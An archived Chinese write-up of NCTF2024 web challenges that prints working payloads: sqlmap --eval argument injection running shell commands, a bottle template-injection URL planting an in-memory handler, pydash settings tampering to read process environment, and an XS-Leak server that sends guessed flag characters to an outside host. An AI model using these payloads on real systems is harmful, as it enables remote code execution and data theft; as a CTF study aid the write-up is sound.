---
title: NCTF2024
author: le0n
blog_name: le0n's blog
blog_url: https://le0n.top/
source_url: https://le0n.top/archives/lhrw27dtbeoyyg56
published_at: '2025-03-25'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- ctfwp
summary: sqlmap-master shell=flase，只能参数注入，sqlmap是提供了这个参数的
license: 版权归原作者所有
content_hash: sha256:f5c43155f7ba0b40cf453b4694c9e374c34cd9f57078d46b7d12bb61308aba78
---

> **原文标题**：NCTF2024
> **作者 / 博客**：le0n（[le0n's blog](https://le0n.top/)）
> **原文链接**：<https://le0n.top/archives/lhrw27dtbeoyyg56>
> **发布日期**：2025-03-25 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-03-25*

更新于
*2026-03-
16*

作者
*Administrator*

*9~11 分钟*
阅读

![](./images/01.webp)

# sqlmap-master

shell=flase，只能参数注入，sqlmap是提供了这个参数的

![](./images/02.webp)

实测如果host不存在执行不了，而机器不出网，所以使用127.0.0.1

`127.0.0.1 --eval=__import__('os').system('env>/app/index.html')`

nctf{e3e4014b-fa3b-4bf7-b751-9ffd3a7633de}

# ez_dash

%exec()能模板注入任意代码执行，没回显我们打内存马

`__import__('sys').modules['__main__'].__dict__['bottle'].error(404)(lambda e:__import__('os').popen('env').read())`

```java
http://39.106.16.204:11883/render?path=aas123%0a%exec(%22__import__('sys')%22%2Bchr(46)%2B%22modules%5B'__main__'%5D%22%2Bchr(46)%2B%22__dict__%5B'bottle'%5D%22%2Bchr(46)%2B%22error(404)(lambda%20e%3A__import__('os')%22%2Bchr(46)%2B%22popen('env')%22%2Bchr(46)%2B%22read())%22)%0a
```

然后访问任意不存在的路由拿到flag

![](./images/03.webp)

# ez_dash_revenge

pydash最新版ban掉了__globals__和__builtins__，但这题依然能打，因为本身提供了访问globals

![](./images/04.webp)

先把ban去掉，拿回属于我们的__globals__

```java
http://127.0.0.1:8000/setValue?name=pydash
{"path":"helpers.RESTRICTED_KEYS","value":""}
```

然后把模板路径改了，（直接用setval方法的全局作用域）

```java
http://39.106.16.204:14955/setValue?name=setval
{"path":"__globals__.bottle.TEMPLATE_PATH","value":["/proc/self/","/"]}
```

然后就能把environ渲染出来力

```java
http://39.106.16.204:14955/render?path=environ
```

# internal_api

简单的xleak，search成功与否返回不同的状态码

不太会js，只能让bot多访问几次sever（

```python
from flask import Flask, render_template, request, render_template_string

app = Flask(import_name=__name__)
dic=[' ','-','a', 'b', 'c', 'd', 'e', 'f', 'g', 'h', 'i', 'j', 'k', 'l', 'm', 'n', 'o', 'p', 'q', 'r', 's', 't', 'u', 'v', 'w', 'x', 'y', 'z','0', '1', '2', '3', '4', '5', '6', '7', '8', '9']

FLAG = "nctf{"

@app.route('/')def index():
    global FLAG
    html = '''
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <title>Title</title>
    </head>
    <body>

    </body>

    '''
    for i in dic:
        html += f'''<script src="http://127.0.0.1:8000/internal/search?s={FLAG + i}" onload="fetch('http://115.120.246.103:1234/flag?c={FLAG + i}')"></script>'''
    return render_template_string(html)
@app.route('/flag',methods=['GET'])def flag():
    global FLAG
    FLAG=request.args.get('c')
    print(FLAG)
    return "ok"if __name__ == '__main__':
    app.run(host="0.0.0.0",port=1234)
```

# MISC

## QRcode Reconstruction

![](./images/05.webp)

![](./images/06.webp)

[ctfwp](/tags/ctfwp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[下一篇

动态路由与静态资源目录的混淆](/archives/em32pco1i0yhg9ri)
[上一篇

JNDI注入浅析](/archives/etmmec6zzxtpqiur)
